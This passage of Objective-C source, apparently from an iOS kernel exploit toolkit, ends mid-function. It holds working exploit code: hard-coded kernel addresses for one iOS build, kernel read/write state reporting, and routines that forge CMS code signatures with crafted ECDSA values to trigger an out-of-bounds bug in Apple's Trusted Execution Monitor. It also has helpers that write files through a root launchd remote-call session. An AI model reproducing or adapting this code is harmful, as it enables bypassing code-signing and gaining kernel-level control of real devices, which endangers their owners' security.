// Sources/Modules/KPDeviceInfoModule.m
#import "KPDeviceInfoModule.h"
#import "krw.h"
#import "target_profile.h"

#import "KPRootRemoteCallModule.h"
#import "KPStage3KernelHelpers.h"
#import "KPLog.h"

#import <CommonCrypto/CommonDigest.h>
#import <errno.h>
#import <fcntl.h>
#import <signal.h>
#import <spawn.h>
#import <stdatomic.h>
#import <string.h>
#import <sys/stat.h>
#import <sys/time.h>
#import <sys/sysctl.h>
#import <sys/utsname.h>
#import <sys/mman.h>
#import <sys/wait.h>
#import <time.h>
#import <unistd.h>

@interface KPDeviceInfoModule ()
@property (nonatomic, copy) NSString *identifier;
@property (nonatomic, copy) NSString *title;
@property (nonatomic, copy) NSString *subtitle;
@property (nonatomic, copy) NSString *icon;
@property (nonatomic, assign) KPTestSection section;
@end

@implementation KPDeviceInfoModule

- (instancetype)init {
    self = [super init];
    if (self) {
        _identifier = @"device.info";
        _title = @"Device Info & KRW Profile";
        _subtitle = @"Model, build, uid/pid, Terminus profile & KRW state";
        _icon = @"iphone";
        _section = KPTestSectionDevice;
    }
    return self;
}

static NSString *KPDeviceSysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0 || size > 4096) {
        return @"unavailable";
    }
    NSMutableData *data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) {
        return @"unavailable";
    }
    const char *bytes = data.bytes;
    size_t length = strnlen(bytes, size);
    NSString *value = [[NSString alloc] initWithBytes:bytes length:length encoding:NSUTF8StringEncoding];
    return value.length ? value : @"unavailable";
}

- (NSString *)runReport {
    NSMutableString *report = [NSMutableString stringWithString:@"=== KexProofV6 Device Info ===\n"];
    [report appendFormat:@"Collected: %@\n", [NSDate date]];

    NSProcessInfo *process = NSProcessInfo.processInfo;
    NSOperatingSystemVersion version = process.operatingSystemVersion;
    NSString *versionString = [NSString stringWithFormat:@"%ld.%ld.%ld",
                               (long)version.majorVersion,
                               (long)version.minorVersion,
                               (long)version.patchVersion];

    struct utsname systemInfo = {0};
    NSString *machine = @"unavailable";
    if (uname(&systemInfo) == 0) {
        machine = [NSString stringWithUTF8String:systemInfo.machine] ?: @"unknown";
        [report appendFormat:@"Machine: %@\nKernel: %s\n", machine, systemInfo.version];
    } else {
        [report appendFormat:@"uname failed: %s\n", strerror(errno)];
    }

    NSString *build = KPDeviceSysctlString("kern.osversion");
    const KRWTargetProfile *profile = KRWTargetProfileFind(machine, build);
    [report appendFormat:@"iOS: %@ (%@)\n", versionString, build];
    [report appendFormat:@"Process: pid=%d uid=%d euid=%d gid=%d egid=%d\n",
     getpid(), getuid(), geteuid(), getgid(), getegid()];
    [report appendFormat:@"Terminus profile: %@\n", KRWTargetProfileName(profile)];
    [report appendFormat:@"KRW active: %@\n", krw_is_ready() ? @"YES" : @"NO"];
    if (krw_is_ready()) {
        KRWInfo info = krw_info();
        [report appendFormat:@"KRW base=0x%llx slide=0x%llx caps=0x%llx\n",
         (unsigned long long)info.kernelBase,
         (unsigned long long)info.kernelSlide,
         (unsigned long long)info.capabilities];
    }
    [report appendString:@"\nVERDICT: DEVICE_INFO_READY\n"];
    return report;
}

@end

// ============================================================================
#pragma mark - KPTXMWindowBugModule (TXM bit-reader L<4 OOB check, 24A446 only)

#include "KPTXMTriggerCerts.inc"

static const uint64_t kXTUnslidTXMProfileRetRA  = 0xfffffff00915b038ULL;
static const uint64_t kXTUnslidMACVNodeOuterRA1 = 0xfffffff00afe4584ULL;
static const uint64_t kXTUnslidMACVNodeOuterRA2 = 0xfffffff00afe478cULL;
static const uint64_t kXTUnslidAmfidRetRA       = 0xfffffff00915a9fcULL;
static const uint64_t kXTUnslidDedupListHead    = 0xfffffff00b3a4588ULL;
static const uint64_t kXTUnslidCSMFlagByte      = 0xfffffff007d3d0c0ULL;

static NSString *KPXTDocumentsDir(void) {
    NSString *d = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    return d.length ? d : NSTemporaryDirectory();
}

static NSString *KPXTTraceFilePath(void) {
    return [KPXTDocumentsDir() stringByAppendingPathComponent:@"txm_bug_trace.log"];
}

static void KPXTFsyncDir(NSString *dirPath) {
    int dfd = open(dirPath.fileSystemRepresentation, O_RDONLY | O_CLOEXEC);
    if (dfd >= 0) {
        fsync(dfd);
        close(dfd);
    }
}

static void KPXTWriteTraceSync(NSString *line) {
    NSString *payload = [line hasSuffix:@"\n"] ? line : [line stringByAppendingString:@"\n"];
    NSData *d = [payload dataUsingEncoding:NSUTF8StringEncoding];
    if (!d.length) return;
    NSString *path = KPXTTraceFilePath();
    int fd = open(path.fileSystemRepresentation, O_WRONLY | O_CREAT | O_APPEND | O_CLOEXEC, 0644);
    if (fd >= 0) {
        const uint8_t *p = (const uint8_t *)d.bytes;
        size_t left = d.length;
        while (left > 0) {
            ssize_t w = write(fd, p, left);
            if (w <= 0) break;
            p += w;
            left -= (size_t)w;
        }
        fsync(fd);
        close(fd);
    }
}

static void KPXTOut(NSMutableString *report, NSString *fmt, ...) {
    va_list args;
    va_start(args, fmt);
    NSString *line = [[NSString alloc] initWithFormat:fmt arguments:args];
    va_end(args);
    if (report) [report appendFormat:@"%@\n", line];
    [KPLog.shared append:line];
    KPXTWriteTraceSync(line);
}

static void KPXTSetDurableStage(NSString *stage) {
    [KPLog.shared setBreadcrumb:stage];
    NSString *p = [KPXTDocumentsDir() stringByAppendingPathComponent:@"txm_bug_stage.txt"];
    NSData *d = [[stage stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding];
    int fd = open(p.fileSystemRepresentation, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (fd >= 0) {
        if (d.length) (void)write(fd, d.bytes, d.length);
        fsync(fd);
        close(fd);
        KPXTFsyncDir(KPXTDocumentsDir());
    }
}

static double KPXTMonoSec(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

#pragma mark DER helpers (minimal, strict-bounded)

typedef struct {
    uint64_t tag;
    size_t tlvOff;
    size_t tlvLen;
    size_t contentOff;
    size_t contentLen;
} KPDerSpan;

static BOOL KPDerReadSpan(const uint8_t *base, size_t total, size_t startOff, KPDerSpan *out) {
    if (!base || !out || startOff >= total) return NO;
    size_t p = startOff;
    uint8_t b0 = base[p++];
    uint64_t tag = b0;
    if ((b0 & 0x1f) == 0x1f) {
        tag = 0;
        int count = 0;
        while (1) {
            if (p >= total || count >= 4) return NO;
            uint8_t b = base[p++];
            tag = (tag << 7) | (uint64_t)(b & 0x7f);
            count++;
            if (!(b & 0x80)) break;
        }
    }
    if (p >= total) return NO;
    uint8_t lb = base[p++];
    size_t contentLen = 0;
    if (!(lb & 0x80)) {
        contentLen = lb;
    } else {
        size_t n = (size_t)(lb & 0x7f);
        if (n == 0 || n > 4 || p + n > total) return NO;
        for (size_t i = 0; i < n; i++) {
            contentLen = (contentLen << 8) | base[p++];
        }
    }
    if (contentLen > total - p) return NO;
    out->tag = tag;
    out->tlvOff = startOff;
    out->tlvLen = (p + contentLen) - startOff;
    out->contentOff = p;
    out->contentLen = contentLen;
    return YES;
}

static size_t KPDerEncodeLen(uint8_t *out, size_t len) {
    if (len < 0x80) {
        out[0] = (uint8_t)len;
        return 1;
    }
    uint8_t tmp[8];
    size_t n = 0;
    size_t v = len;
    while (v > 0) {
        tmp[n++] = (uint8_t)(v & 0xff);
        v >>= 8;
    }
    out[0] = (uint8_t)(0x80 | n);
    for (size_t i = 0; i < n; i++) out[1 + i] = tmp[n - 1 - i];
    return 1 + n;
}

static NSData *KPDerMakeTLV(uint8_t tagByte, const uint8_t *content, size_t len) {
    uint8_t hdr[10];
    hdr[0] = tagByte;
    size_t ln = KPDerEncodeLen(hdr + 1, len);
    NSMutableData *m = [NSMutableData dataWithLength:1 + ln + len];
    uint8_t *dst = (uint8_t *)m.mutableBytes;
    memcpy(dst, hdr, 1 + ln);
    if (len > 0) memcpy(dst + 1 + ln, content, len);
    return m;
}

static BOOL KPCollectChildSpans(const uint8_t *base, size_t total, size_t contentOff,
                                size_t contentLen, NSMutableArray<NSValue *> *outOffsets) {
    size_t p = contentOff;
    size_t end = contentOff + contentLen;
    if (end > total) return NO;
    while (p < end) {
        KPDerSpan sp;
        if (!KPDerReadSpan(base, total, p, &sp)) return NO;
        if (sp.tlvLen == 0) return NO;
        [outOffsets addObject:[NSValue valueWithRange:NSMakeRange(sp.tlvOff, sp.tlvLen)]];
        p += sp.tlvLen;
    }
    return (p == end);
}

static BOOL KPXTFindSignedDataSpan(NSData *cms, KPDerSpan *outRoot, KPDerSpan *outSD) {
    const uint8_t *b = (const uint8_t *)cms.bytes;
    size_t total = cms.length;
    KPDerSpan root;
    if (!KPDerReadSpan(b, total, 0, &root)) return NO;
    if (root.tag != 0x30) return NO;
    NSMutableArray<NSValue *> *ch = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, root.contentOff, root.contentLen, ch)) return NO;
    for (NSValue *v in ch) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return NO;
        if (sp.tag != 0xa0) continue;
        KPDerSpan inner;
        if (KPDerReadSpan(b, total, sp.contentOff, &inner) && inner.tag == 0x30) {
            if (outRoot) *outRoot = root;
            if (outSD) *outSD = inner;
            return YES;
        }
    }
    return NO;
}

static BOOL KPXTExtractGenuineCertsAndUUID(NSData *cms, NSMutableArray<NSData *> **outCerts,
                                           NSString **outUUID, NSData **outEContent) {
    const uint8_t *b = (const uint8_t *)cms.bytes;
    size_t total = cms.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(cms, &root, &sd)) return NO;
    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return NO;

    NSMutableArray<NSData *> *certs = [NSMutableArray array];
    for (NSValue *v in sdCh) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return NO;
        if (sp.tag == 0xa0) {
            NSMutableArray<NSValue *> *certCh = [NSMutableArray array];
            if (KPCollectChildSpans(b, total, sp.contentOff, sp.contentLen, certCh)) {
                for (NSValue *cv in certCh) {
                    NSRange cr = cv.rangeValue;
                    KPDerSpan csp;
                    if (KPDerReadSpan(b, total, cr.location, &csp) && csp.tag == 0x30) {
                        [certs addObject:[NSData dataWithBytes:b + csp.tlvOff length:csp.tlvLen]];
                    }
                }
            }
        }
    }

    NSData *eContent = nil;
    for (NSValue *v in sdCh) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) continue;
        if (sp.tag != 0x30) continue;
        NSMutableArray<NSValue *> *eciCh = [NSMutableArray array];
        if (KPCollectChildSpans(b, total, sp.contentOff, sp.contentLen, eciCh)) {
            for (NSValue *ev in eciCh) {
                NSRange er = ev.rangeValue;
                KPDerSpan esp;
                if (!KPDerReadSpan(b, total, er.location, &esp) || esp.tag != 0xa0) continue;
                KPDerSpan oct;
                if (KPDerReadSpan(b, total, esp.contentOff, &oct) && oct.tag == 0x04) {
                    eContent = [NSData dataWithBytes:b + oct.contentOff length:oct.contentLen];
                }
            }
        }
        if (eContent) break;
    }

    NSString *uuid = nil;
    if (eContent.length) {
        NSString *xml = [[NSString alloc] initWithData:eContent encoding:NSUTF8StringEncoding];
        if (xml) {
            NSRange kr = [xml rangeOfString:@"<key>UUID</key>"];
            if (kr.location != NSNotFound) {
                NSRange sr = [xml rangeOfString:@"<string>" options:0 range:NSMakeRange(kr.location + kr.length, xml.length - (kr.location + kr.length))];
                if (sr.location != NSNotFound) {
                    NSUInteger sEnd = sr.location + sr.length;
                    NSRange er = [xml rangeOfString:@"</string>" options:0 range:NSMakeRange(sEnd, xml.length - sEnd)];
                    if (er.location != NSNotFound) {
                        uuid = [xml substringWithRange:NSMakeRange(sEnd, er.location - sEnd)];
                    }
                }
            }
        }
    }
    if (outCerts) *outCerts = certs;
    if (outUUID) *outUUID = uuid;
    if (outEContent) *outEContent = eContent;
    return YES;
}

static NSData *KPXTBuildCMSWithCertList(NSData *origCMS, NSArray<NSData *> *certList) {
    const uint8_t *b = (const uint8_t *)origCMS.bytes;
    size_t total = origCMS.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(origCMS, &root, &sd)) return nil;

    NSMutableData *certsBody = [NSMutableData data];
    for (NSData *c in certList) {
        if (c.length < 8 || ((const uint8_t *)c.bytes)[0] != 0x30) return nil;
        KPDerSpan cs;
        if (!KPDerReadSpan((const uint8_t *)c.bytes, c.length, 0, &cs) || cs.tlvLen != c.length) return nil;
        [certsBody appendData:c];
    }
    NSData *certsA0 = KPDerMakeTLV(0xa0, (const uint8_t *)certsBody.bytes, certsBody.length);

    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return nil;
    NSMutableData *sdBody = [NSMutableData data];
    BOOL replaced = NO;
    NSInteger fallbackInsertAfter = -1;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        NSRange r = [sdCh[i] rangeValue];
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0x30 && i >= 2 && fallbackInsertAfter < 0) fallbackInsertAfter = (NSInteger)i;
        if (sp.tag == 0xa0 && !replaced) {
            [sdBody appendData:certsA0];
            replaced = YES;
            continue;
        }
        [sdBody appendBytes:b + r.location length:r.length];
    }
    if (!replaced) {
        if (fallbackInsertAfter < 0) return nil;
        sdBody = [NSMutableData data];
        for (NSUInteger i = 0; i < sdCh.count; i++) {
            NSRange r = [sdCh[i] rangeValue];
            [sdBody appendBytes:b + r.location length:r.length];
            if ((NSInteger)i == fallbackInsertAfter) [sdBody appendData:certsA0];
        }
    }
    NSData *newSD = KPDerMakeTLV(0x30, (const uint8_t *)sdBody.bytes, sdBody.length);
    NSData *newA0 = KPDerMakeTLV(0xa0, (const uint8_t *)newSD.bytes, newSD.length);

    NSMutableArray<NSValue *> *rootCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, root.contentOff, root.contentLen, rootCh)) return nil;
    NSMutableData *ciBody = [NSMutableData data];
    BOOL ciReplaced = NO;
    for (NSValue *v in rootCh) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0xa0 && !ciReplaced) {
            [ciBody appendData:newA0];
            ciReplaced = YES;
        } else {
            [ciBody appendBytes:b + r.location length:r.length];
        }
    }
    if (!ciReplaced) [ciBody appendData:newA0];
    return KPDerMakeTLV(0x30, (const uint8_t *)ciBody.bytes, ciBody.length);
}

static NSUInteger KPXTCountCertsInCMS(NSData *cms) {
    NSMutableArray<NSData *> *certs = nil;
    if (!KPXTExtractGenuineCertsAndUUID(cms, &certs, nil, nil)) return NSUIntegerMax;
    return certs.count;
}

static NSData *KPXTBlob(const uint8_t *p, size_t n) {
    return [NSData dataWithBytes:p length:n];
}

static const uint8_t kXTP256OrderN[32] = {
    0xff,0xff,0xff,0xff,0x00,0x00,0x00,0x00,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,
    0xbc,0xe6,0xfa,0xad,0xa7,0x17,0x9e,0x84,0xf3,0xb9,0xca,0xc2,0xfc,0x63,0x25,0x51
};

static int KPXTBE32Cmp(const uint8_t a[32], const uint8_t b[32]) {
    for (int i = 0; i < 32; i++) {
        if (a[i] < b[i]) return -1;
        if (a[i] > b[i]) return 1;
    }
    return 0;
}

static void KPXTBE32Sub(uint8_t a[32], const uint8_t b[32]) {
    uint16_t borrow = 0;
    for (int i = 31; i >= 0; i--) {
        int diff = (int)a[i] - (int)b[i] - (int)borrow;
        if (diff < 0) {
            diff += 256;
            borrow = 1;
        } else {
            borrow = 0;
        }
        a[i] = (uint8_t)diff;
    }
}

static void KPXTDigestModP256N(const uint8_t *digest, size_t dlen, uint8_t out32[32]) {
    memset(out32, 0, 32);
    for (size_t i = 0; i < dlen; i++) {
        uint8_t byte = digest[i];
        for (int bit = 7; bit >= 0; bit--) {
            uint8_t carry = 0;
            for (int j = 31; j >= 0; j--) {
                uint16_t v = ((uint16_t)out32[j] << 1) | carry;
                carry = (uint8_t)(v >> 8);
                out32[j] = (uint8_t)(v & 0xff);
            }
            out32[31] |= (uint8_t)((byte >> bit) & 1);
            if (carry || KPXTBE32Cmp(out32, kXTP256OrderN) >= 0) {
                KPXTBE32Sub(out32, kXTP256OrderN);
            }
        }
    }
    BOOL allZero = YES;
    for (int i = 0; i < 32; i++) {
        if (out32[i] != 0) { allZero = NO; break; }
    }
    if (allZero) out32[31] = 1;
}

static NSData *KPXTDerMakeBigInt(const uint8_t *be, size_t len) {
    size_t i = 0;
    while (i + 1 < len && be[i] == 0) i++;
    NSMutableData *body = [NSMutableData data];
    if (be[i] & 0x80) {
        uint8_t z = 0;
        [body appendBytes:&z length:1];
    }
    [body appendBytes:be + i length:len - i];
    return KPDerMakeTLV(0x02, (const uint8_t *)body.bytes, body.length);
}

static BOOL KPXTExtractIssuerAndSerial(NSData *cert, NSData **outIssuer, NSData **outSerial) {
    const uint8_t *b = (const uint8_t *)cert.bytes;
    size_t total = cert.length;
    KPDerSpan cRoot;
    if (!KPDerReadSpan(b, total, 0, &cRoot) || cRoot.tag != 0x30) return NO;
    NSMutableArray<NSValue *> *cCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, cRoot.contentOff, cRoot.contentLen, cCh) || cCh.count < 3) return NO;
    NSRange tbsR = [cCh[0] rangeValue];
    KPDerSpan tbs;
    if (!KPDerReadSpan(b, total, tbsR.location, &tbs) || tbs.tag != 0x30) return NO;
    NSMutableArray<NSValue *> *tCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, tbs.contentOff, tbs.contentLen, tCh) || tCh.count < 5) return NO;
    KPDerSpan serSp, issSp;
    NSRange r0 = [tCh[0] rangeValue];
    KPDerSpan sp0;
    if (!KPDerReadSpan(b, total, r0.location, &sp0)) return NO;
    NSUInteger idxSerial = (sp0.tag == 0xa0) ? 1 : 0;
    if (idxSerial + 2 >= tCh.count) return NO;
    NSRange sr = [tCh[idxSerial] rangeValue];
    NSRange ir = [tCh[idxSerial + 2] rangeValue];
    if (!KPDerReadSpan(b, total, sr.location, &serSp) || serSp.tag != 0x02) return NO;
    if (!KPDerReadSpan(b, total, ir.location, &issSp) || issSp.tag != 0x30) return NO;
    if (outSerial) *outSerial = [NSData dataWithBytes:b + serSp.tlvOff length:serSp.tlvLen];
    if (outIssuer) *outIssuer = [NSData dataWithBytes:b + issSp.tlvOff length:issSp.tlvLen];
    return YES;
}

static NSData *KPXTBuildCMSWithSignerECDSA(NSData *origCMS, NSArray<NSData *> *certList,
                                           NSData *signerCert, BOOL isTrig) {
    NSData *issuerTLV = nil, *serialTLV = nil;
    if (!KPXTExtractIssuerAndSerial(signerCert, &issuerTLV, &serialTLV)) return nil;

    const uint8_t *b = (const uint8_t *)origCMS.bytes;
    size_t total = origCMS.length;
    KPDerSpan root, sd;
    if (!KPXTFindSignedDataSpan(origCMS, &root, &sd)) return nil;
    NSMutableArray<NSValue *> *sdCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sd.contentOff, sd.contentLen, sdCh)) return nil;

    // Extract eContent and locate SignerInfos (last SET 0x31 in SignedData).
    NSData *eContent = nil;
    NSInteger signerInfosIdx = -1;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        NSRange r = [sdCh[i] rangeValue];
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0x30 && !eContent) {
            NSMutableArray<NSValue *> *eciCh = [NSMutableArray array];
            if (KPCollectChildSpans(b, total, sp.contentOff, sp.contentLen, eciCh)) {
                for (NSValue *ev in eciCh) {
                    NSRange er = ev.rangeValue;
                    KPDerSpan esp, oct;
                    if (KPDerReadSpan(b, total, er.location, &esp) && esp.tag == 0xa0 &&
                        KPDerReadSpan(b, total, esp.contentOff, &oct) && oct.tag == 0x04) {
                        eContent = [NSData dataWithBytes:b + oct.contentOff length:oct.contentLen];
                    }
                }
            }
        } else if (sp.tag == 0x31) {
            signerInfosIdx = (NSInteger)i;
        }
    }
    if (signerInfosIdx < 0) return nil;

    NSRange sisR = [sdCh[(NSUInteger)signerInfosIdx] rangeValue];
    KPDerSpan sisSp;
    if (!KPDerReadSpan(b, total, sisR.location, &sisSp)) return nil;
    NSMutableArray<NSValue *> *sisCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, sisSp.contentOff, sisSp.contentLen, sisCh) || sisCh.count < 1) return nil;
    NSRange siR = [sisCh[0] rangeValue];
    KPDerSpan siSp;
    if (!KPDerReadSpan(b, total, siR.location, &siSp) || siSp.tag != 0x30) return nil;
    NSMutableArray<NSValue *> *siCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, siSp.contentOff, siSp.contentLen, siCh) || siCh.count < 5) return nil;

    NSRange digR = [siCh[2] rangeValue];
    KPDerSpan digSp;
    if (!KPDerReadSpan(b, total, digR.location, &digSp) || digSp.tag != 0x30) return nil;
    NSMutableArray<NSValue *> *digCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, digSp.contentOff, digSp.contentLen, digCh) || digCh.count < 1) return nil;
    KPDerSpan digOid;
    if (!KPDerReadSpan(b, total, [digCh[0] rangeValue].location, &digOid) || digOid.tag != 0x06) return nil;

    NSData *signedAttrsOrig = nil;
    NSData *toHash = eContent;
    NSRange r3 = [siCh[3] rangeValue];
    KPDerSpan sp3;
    if (!KPDerReadSpan(b, total, r3.location, &sp3)) return nil;
    if (sp3.tag == 0xa0) {
        signedAttrsOrig = [NSData dataWithBytes:b + sp3.tlvOff length:sp3.tlvLen];
        toHash = KPDerMakeTLV(0x31, b + sp3.contentOff, sp3.contentLen);
    }
    if (!toHash.length) return nil;

    static const uint8_t kOidSha1[]   = { 0x2b, 0x0e, 0x03, 0x02, 0x1a };
    static const uint8_t kOidSha256[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x01 };
    static const uint8_t kOidSha384[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x02 };
    static const uint8_t kOidSha512[] = { 0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 0x03 };

    uint8_t digestBuf[64] = {0};
    size_t digestLen = 0;
    const uint8_t *oidPtr = b + digOid.contentOff;
    if (digOid.contentLen == sizeof(kOidSha1) && memcmp(oidPtr, kOidSha1, sizeof(kOidSha1)) == 0) {
        CC_SHA1(toHash.bytes, (CC_LONG)toHash.length, digestBuf);
        digestLen = CC_SHA1_DIGEST_LENGTH;
    } else if (digOid.contentLen == sizeof(kOidSha256) && memcmp(oidPtr, kOidSha256, sizeof(kOidSha256)) == 0) {
        CC_SHA256(toHash.bytes, (CC_LONG)toHash.length, digestBuf);
        digestLen = CC_SHA256_DIGEST_LENGTH;
    } else if (digOid.contentLen == sizeof(kOidSha384) && memcmp(oidPtr, kOidSha384, sizeof(kOidSha384)) == 0) {
        CC_SHA384(toHash.bytes, (CC_LONG)toHash.length, digestBuf);
        digestLen = CC_SHA384_DIGEST_LENGTH;
    } else if (digOid.contentLen == sizeof(kOidSha512) && memcmp(oidPtr, kOidSha512, sizeof(kOidSha512)) == 0) {
        CC_SHA512(toHash.bytes, (CC_LONG)toHash.length, digestBuf);
        digestLen = CC_SHA512_DIGEST_LENGTH;
    } else {
        return nil;
    }

    NSData *sigSeq = nil;
    if (isTrig) {
        uint8_t eBytes[32];
        KPXTDigestModP256N(digestBuf, digestLen, eBytes);
        NSData *intE = KPXTDerMakeBigInt(eBytes, 32);
        NSMutableData *rs = [NSMutableData dataWithData:intE];
        [rs appendData:intE];
        sigSeq = KPDerMakeTLV(0x30, (const uint8_t *)rs.bytes, rs.length);
    } else {
        uint8_t oneByte = 1;
        NSData *intOne = KPDerMakeTLV(0x02, &oneByte, 1);
        NSMutableData *rs = [NSMutableData dataWithData:intOne];
        [rs appendData:intOne];
        sigSeq = KPDerMakeTLV(0x30, (const uint8_t *)rs.bytes, rs.length);
    }
    NSData *sigOctet = KPDerMakeTLV(0x04, (const uint8_t *)sigSeq.bytes, sigSeq.length);

    // CMS SignerInfo.signatureAlgorithm: SEQUENCE { OID ecPublicKey (1.2.840.10045.2.1) }
    static const uint8_t kEcPubAlgSeq[] = { 0x30, 0x09, 0x06, 0x07, 0x2a, 0x86, 0x48, 0xce, 0x3d, 0x02, 0x01 };
    static const uint8_t kVer1[] = { 0x02, 0x01, 0x01 };

    NSMutableData *sidBody = [NSMutableData dataWithData:issuerTLV];
    [sidBody appendData:serialTLV];
    NSData *newSID = KPDerMakeTLV(0x30, (const uint8_t *)sidBody.bytes, sidBody.length);

    NSMutableData *siBody = [NSMutableData data];
    [siBody appendBytes:kVer1 length:sizeof(kVer1)];
    [siBody appendData:newSID];
    [siBody appendBytes:b + digR.location length:digR.length];
    if (signedAttrsOrig) [siBody appendData:signedAttrsOrig];
    [siBody appendBytes:kEcPubAlgSeq length:sizeof(kEcPubAlgSeq)];
    [siBody appendData:sigOctet];

    NSData *newSI = KPDerMakeTLV(0x30, (const uint8_t *)siBody.bytes, siBody.length);
    NSData *newSignerInfos = KPDerMakeTLV(0x31, (const uint8_t *)newSI.bytes, newSI.length);

    NSMutableData *certsBody = [NSMutableData data];
    for (NSData *c in certList) {
        if (c.length < 8 || ((const uint8_t *)c.bytes)[0] != 0x30) return nil;
        KPDerSpan cs;
        if (!KPDerReadSpan((const uint8_t *)c.bytes, c.length, 0, &cs) || cs.tlvLen != c.length) return nil;
        [certsBody appendData:c];
    }
    NSData *certsA0 = KPDerMakeTLV(0xa0, (const uint8_t *)certsBody.bytes, certsBody.length);

    NSMutableData *sdBody = [NSMutableData data];
    BOOL replacedCerts = NO;
    for (NSUInteger i = 0; i < sdCh.count; i++) {
        NSRange r = [sdCh[i] rangeValue];
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0xa0 && !replacedCerts) {
            [sdBody appendData:certsA0];
            replacedCerts = YES;
        } else if ((NSInteger)i == signerInfosIdx) {
            [sdBody appendData:newSignerInfos];
        } else {
            [sdBody appendBytes:b + r.location length:r.length];
        }
    }
    if (!replacedCerts) return nil;
    NSData *newSD = KPDerMakeTLV(0x30, (const uint8_t *)sdBody.bytes, sdBody.length);
    NSData *newA0 = KPDerMakeTLV(0xa0, (const uint8_t *)newSD.bytes, newSD.length);

    NSMutableArray<NSValue *> *rootCh = [NSMutableArray array];
    if (!KPCollectChildSpans(b, total, root.contentOff, root.contentLen, rootCh)) return nil;
    NSMutableData *ciBody = [NSMutableData data];
    BOOL ciReplaced = NO;
    for (NSValue *v in rootCh) {
        NSRange r = v.rangeValue;
        KPDerSpan sp;
        if (!KPDerReadSpan(b, total, r.location, &sp)) return nil;
        if (sp.tag == 0xa0 && !ciReplaced) {
            [ciBody appendData:newA0];
            ciReplaced = YES;
        } else {
            [ciBody appendBytes:b + r.location length:r.length];
        }
    }
    if (!ciReplaced) [ciBody appendData:newA0];
    return KPDerMakeTLV(0x30, (const uint8_t *)ciBody.bytes, ciBody.length);
}

#pragma mark launchd RemoteCall file & process helpers

typedef struct {
    KPRSession *s;
    int64_t fnAdjust;
    uint64_t bufBase;
    uint64_t setjmpFn;
    uint64_t memsetFn;
    uint64_t openFn;
    uint64_t closeFn;
    uint64_t readFn;
    uint64_t writeFn;
    uint64_t mkdirFn;
    uint64_t chmodFn;
    uint64_t killFn;
    uint64_t accessFn;
} KPXTLd;

static uint64_t KPXT_LdFn(KPXTLd *ctx, const char *name) {
    return KPRTargetFn(KPRFnAddr(name), ctx->fnAdjust);
}

static BOOL KPXT_LdOpenWriteClose(KPXTLd *ctx, uint64_t pathAddr, const uint8_t *bytes, size_t len,
                                  int mode, NSMutableString *ioReport, NSString **errOut) {
    uint64_t oa[3] = { pathAddr, (uint64_t)(O_WRONLY | O_CREAT | O_TRUNC), (uint64_t)mode };
    uint64_t oraw = 0;
    if (!KPRSessionCall(ctx->s, ctx->openFn, oa, 3, NULL, 0, 6000, &oraw, ioReport, "txm.open")) {
        if (errOut) *errOut = @"open call failed";
        return NO;
    }
    int32_t fd = KPRRetInt32(oraw);
    if (fd < 0) {
        if (errOut) *errOut = [NSString stringWithFormat:@"open ret=%d", fd];
        return NO;
    }
    BOOL ok = YES;
    NSString *why = nil;
    @try {
        size_t off = 0;
        while (off < len) {
            uint64_t wa[3] = { (uint64_t)(int64_t)fd, ctx->bufBase + 0x12000 + off, (uint64_t)(len - off) };
            uint64_t wraw = 0;
            if (!KPRSessionCall(ctx->s, ctx->writeFn, wa, 3, NULL, 0, 8000, &wraw, ioReport, "txm.write")) {
                ok = NO; why = @"write call failed"; break;
            }
            int64_t wn = (int64_t)(int32_t)KPRRetInt32(wraw);
            if (wn <= 0) {
                ok = NO; why = [NSString stringWithFormat:@"write ret=%lld off=%zu", (long long)wn, off];
                break;
            }
            off += (size_t)wn;
        }
        if (ok && off != len) {
            ok = NO;
            why = [NSString stringWithFormat:@"short write %zu/%zu", off, len];
        }
    } @finally {
        uint64_t ca[1] = { (uint64_t)(int64_t)fd };
        uint64_t craw = 0;
        KPRSessionCall(ctx->s, ctx->closeFn, ca, 1, NULL, 0, 6000, &craw, ioReport, "txm.close");
    }
    if (!ok && errOut) *errOut = why ?: @"write failed";
    (void)bytes;
